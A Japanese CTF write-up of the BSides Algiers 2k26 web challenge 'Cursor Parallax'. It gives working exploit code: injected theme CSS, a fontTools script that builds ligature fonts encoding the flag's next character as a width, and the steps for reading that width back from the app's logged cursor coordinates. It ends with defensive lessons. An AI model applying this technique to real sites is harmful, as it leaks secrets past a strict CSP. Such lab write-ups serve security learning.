---
title: "フォントの幅でフラグを漏らす｜BSides Algiers 2k26 Cursor Parallax writeup"
slug: bsides-2k26-web-cursor-parallax
date: 2026-12-24
kind: writeup
field: security
summary: "スクリプトも外向きの通信も止められた審査ページから、フラグを 1 文字ずつ読み出す問題。合字フォントで次の 1 文字を幅に変え、アプリ自身が記録するカーソルの座標から読み取った記録。"
comment: "スクリプトも通信も止められてるのに、フォントの幅とカーソルの座標で漏れる。CSS だけでここまでできるのは本当に面白い。"
draft: false
status: "🟢 公開中（2026/12/24）"
---

BSides Algiers 2k26 CTF の web の問題「Cursor Parallax」の writeup。フラグの文字を合字フォントで「幅」に変え、その幅をアプリ自身が記録するカーソルの座標から読み取る。

> our editorial team swears the review workspace is airtight
> they took the scripting out and blocked every outbound request, so what is left to go wrong

- 接続先: `https://web-cursor-parallax.challenges.bsides.shellmates.club`（スタジオ）と `https://player-web-cursor-parallax.challenges.bsides.shellmates.club`（プレーヤー）
- 配布物: `dist.zip`（FastAPI のアプリ一式。`app.py`・`player.py`・`bot.py`・`assets.py`、テンプレート、`static/player.js` など）
- タグ: web, css-injection, font-ligature, xs-leak, side-channel
- フラグ: `shellmates{th3_curs0r_kn0ws_th3_w4y}`

## 最初に見たもの

動画のリンクを登録し、見た目（テーマ CSS）とフォントや画像を付けて「審査」に出すと、審査役のボットがそのページを開く、というアプリ。

審査ページ（`templates/moderation.html`）:

```html
<link rel="stylesheet" href="/static/moderation.css">
<link rel="stylesheet" href="/assets/theme/{{video.id}}.css">
...
<div class="review-workspace">
  <aside class="review-audit"><div class="audit-inner">
    <span class="audit-label">Audit reference</span>
    <span class="audit-mark">{{flag}}</span>
    <span class="audit-note">For internal review</span></div></aside>
  <action-text-attachment ... class="review-attachment">
    <iframe title="Submitted video" src="{{frame_url}}"></iframe>
  </action-text-attachment>
</div>
```

`/assets/theme/{{video.id}}.css` が投稿者の CSS、`.audit-mark` の中身がフラグ、iframe の中身が別オリジンのプレーヤー。

審査ページの CSP（読み込んでよいものを決めるヘッダー。`app.py` 392〜397 行目）:

```
default-src 'none'; script-src 'none'; style-src 'self'; font-src 'self';
img-src 'self'; connect-src 'none'; ... frame-src <プレーヤー>; form-action 'none'
```

ボット（`bot.py`）は、自分のオリジン 2 つ以外への通信をすべて止めたうえで、次のように動く:

```python
await page.goto(f'{BOT_ORIGIN}/moderation/{job_id}', wait_until='networkidle', timeout=15000)
await page.locator('action-text-attachment iframe').wait_for(state='visible', timeout=5000)
await page.mouse.move(146, 174)
await page.mouse.move(926, 463, steps=24)
await page.mouse.move(900, 466, steps=7)
await page.mouse.click(900, 466)          # 最後は必ずページ座標 (900, 466)
```

プレーヤー（`static/player.js`）は、iframe の中でのカーソルの位置を記録用の窓口に送る:

```js
document.addEventListener('pointermove', ev => {
  pointerSample = {x: Math.round(ev.clientX), y: Math.round(ev.clientY)};   // iframe の中での座標
  clearTimeout(sampleTimer);
  sampleTimer = setTimeout(flushMotion, 70);     // 70 ミリ秒止まったら送る
});
stage.addEventListener('click', ev => { clearTimeout(sampleTimer); flushMotion(); send('tap'); ... });
```

- スクリプトは動かせない。外にも送れない。使えるのは **自分の CSS** と、**自分が上げたフォント・画像**だけ。
- フラグ（`.audit-mark`）と iframe は、同じ横並び（flex）の行にある。
- 記録された座標は、投稿者が `/api/studio/videos/{id}/events.csv?job=<ジョブ>` で読める（`app.py` 330〜362 行目）。審査中のジョブでも `load` と `move` は保存される（`player.py` 80 行目）。

## 穴

1. フラグの文字の**幅**で、右隣の iframe の左端の位置が決まる。
2. ボットのカーソルはページ上の決まった位置 (900, 466) で止まる。プレーヤーが記録する x は iframe の中での座標なので、**記録される x = 900 − iframe の左端**。つまり、フラグの文字の幅が、アプリ自身の記録に書き戻される。
3. 幅は、自分のフォントで自由に決められる。フォントは `/studio/videos/{id}/assets` に上げられ、検査（`assets.py`）は「fontTools で読めて、必要な表がある」ことだけ。**合字**（リガチャ。決まった文字の並びを 1 つの字形に置き換えるフォントの機能）の中身までは見ない。

題名どおり、視点（iframe）がずれることでカーソルの見かけの位置が変わる「視差」を読む問題。

## 攻め方

### 1. 「次の 1 文字」で幅が変わるフォントを作る

- 印字できる ASCII（0x20〜0x7e の 95 文字）の字形は、すべて幅 0 にする。
- 合字を 95 個入れる。「分かっている先頭部分 + 候補の 1 文字」の並びを、候補ごとに幅の違う字形に置き換える。
- 幅は `(文字コード − 32 + 1) × 80` ユニット。1em = 1000 ユニットで、文字の大きさを 100px にするので、**1 文字あたり 8px 刻み**（空白 = 8px、`~` = 760px）。

最初は先頭部分が `shellmates{` なので、たとえば次のような規則になる（字形の名前は `c` + 文字コードの 16 進）:

```
feature liga {
  sub c73 c68 c65 c6C c6C c6D c61 c74 c65 c73 c7B c20 by w0;    # "shellmates{ " → 幅 8px
  sub c73 c68 c65 c6C c6C c6D c61 c74 c65 c73 c7B c21 by w1;    # "shellmates{!" → 幅 16px
  ...
} liga;
```

合字にならなかった残りの文字は幅 0 なので、`.audit-mark` の幅は「次の 1 文字」だけで決まる。

### 2. テーマ CSS で、iframe の左端 = フラグの幅 にする

```css
@font-face{font-family:lk0;src:url(/assets/1203/lk0.ttf)}
html,body{overflow:hidden}
.review-workspace{position:fixed;left:0;top:0;padding:0;margin:0;max-width:none;width:6000px;height:800px;min-height:0;z-index:9999;gap:0}
.review-audit{padding:0;margin:0}.audit-inner{padding:0}
.audit-label,.audit-note{display:none}
.audit-mark{font-family:lk0;font-size:100px;line-height:28px;letter-spacing:0;font-variant-ligatures:normal;font-feature-settings:"liga" 1}
.review-attachment{flex:0 0 1200px;width:1200px;height:800px;border:0;box-shadow:none}
.review-attachment iframe{width:1200px;height:800px}
```

- `.review-workspace` を画面の左上に固定し、余白・枠・ほかのラベルを消す。これで iframe の左端は、`.audit-mark` の幅そのものになる。
- iframe を 1200×800 に広げる。幅が最大の 760px でも、カーソル (900, 466) は iframe の中に入る（x = 140）。記録の窓口が受け付ける範囲（x は 0〜1200、y は 0〜900）にも収まる。
- `letter-spacing:0` は、文字の間隔を空けると合字が効かなくなるため。

### 3. 審査に出して、座標を読む

1. フォントを上げる（`POST /studio/videos/1203/assets`）。
2. テーマを保存する（`POST /studio/videos/1203/theme`）。
3. 審査に出す（`POST /studio/videos/1203/submit`）。
4. `GET /api/studio/videos/1203/reviews` でジョブが `done` になるのを待つ。
5. `GET /api/studio/videos/1203/events.csv?job=<ジョブ>` を読み、`move` の `cursor_x` を取る。

ボットは動かしている途中では 70 ミリ秒止まらないので、記録に残る `move` は、クリックのときに送られる最後の 1 件だけだった。

計算:

```
幅     = 900 − cursor_x
文字   = chr(32 + 幅 / 8 − 1)
```

最初の回は `cursor_x = 220`、`cursor_y = 466`。幅 = 900 − 220 = 680、680 / 8 = 85、文字コード = 32 + 85 − 1 = 116 = `t`。y が 466 のままなのは、iframe の上端が 0 だから。

`cursor_x = 900`（幅 0）なら、どの合字にも当たらなかった、という印になる。

### 4. `}` が出るまで繰り返す

分かった文字を先頭部分に足して、フォントを作り直し、同じ手順を回す。1 回の審査で 1 文字。`shellmates{` の後ろは 25 文字なので、審査は 25 回で済んだ（1 アカウントの上限は 80 回）。

## スクリプトの要点

フォントは fontTools の `FontBuilder` で組み、合字は `addOpenTypeFeaturesFromString` で入れた。

```python
CHARS = [chr(c) for c in range(32, 127)]
STEP = 8  # 1 文字あたりの px

def font(prefix):
    names = ['.notdef'] + ['c%02X' % ord(c) for c in CHARS] + ['w%d' % i for i in range(len(CHARS))]
    fb = FontBuilder(1000, isTTF=True)
    fb.setupGlyphOrder(names)
    fb.setupCharacterMap({ord(c): 'c%02X' % ord(c) for c in CHARS})
    empty = TTGlyphPen(None).glyph()
    fb.setupGlyf({n: empty for n in names})
    m = {n: (0, 0) for n in names}                       # ふつうの文字は幅 0
    for i in range(len(CHARS)):
        m['w%d' % i] = ((i + 1) * STEP * 10, 0)          # 合字の字形だけ幅を持つ
    fb.setupHorizontalMetrics(m)
    ...
    pre = ' '.join('c%02X' % ord(c) for c in prefix)
    rules = '\n'.join('sub %s c%02X by w%d;' % (pre, ord(c), i) for i, c in enumerate(CHARS))
    addOpenTypeFeaturesFromString(fb.font,
        'languagesystem DFLT dflt; languagesystem latn dflt;\nfeature liga {\n%s\n} liga;' % rules)
```

読み取りの側:

```python
x = mv[0][0]            # CSV は新しい順。先頭が最後の位置（ページ x = 900）
w = 900 - x
c = CHARS[w // STEP - 1]
```

フォントのファイル名と `font-family` は、回ごとに `lk0` / `lk1` と入れ替えた（前の回のフォントが使い回されないようにするため）。

## 実行結果

スクリプトが保存した状態（`state.json`。パスワードとクッキーは省いた）:

```
{'user': 'cp_a3fdb082de', 'vid': 1203, 'known': 'shellmates{th3_curs0r_kn0ws_th3_w4y}'}
```

回ごとの出力（ジョブ ID と `cursor_x`）はファイルに残していない。

フラグを送信して正解だった。

## つまずいた点

- 大きくは詰まらなかった。最初の 1 回で `cursor_x = 220` が取れ、8 の倍数だったので、位置の計算が合っていると分かった。
- 気をつけた点は 2 つ。
  - フォントに無い文字があると、代わりのフォントで描かれて幅が狂う。だから、印字できる ASCII をすべて幅 0 の字形として入れた。
  - 元の CSS の枠（`border:2px`）や余白を消さないと、数 px ずれる。8px 刻みなら吸収できるが、消しておけば計算がそのまま合う。

## 学び

- 「スクリプトなし・外向きの通信なし」でも、**レイアウトが変わること**と、**アプリ自身が何かを記録していること**がそろえば、情報は外に出せる。漏らす先は外部のサーバーでなくてよい。
- 合字フォントは、「文字の中身」を「幅」に変える道具になる。先頭部分を固定して次の 1 文字だけを幅にすれば、順番も分かる（文字ごとの幅を足すだけでは、何が含まれるかは分かっても並びは分からない）。
- 秘密の文字列と、投稿者が中身を決められる枠（iframe など）を同じ並びに置くと、位置のずれが漏れ口になる。フォントを上げさせるなら、合字などの置き換えの表（GSUB）を落とすか、秘密のある要素には投稿者の CSS やフォントを当てない。
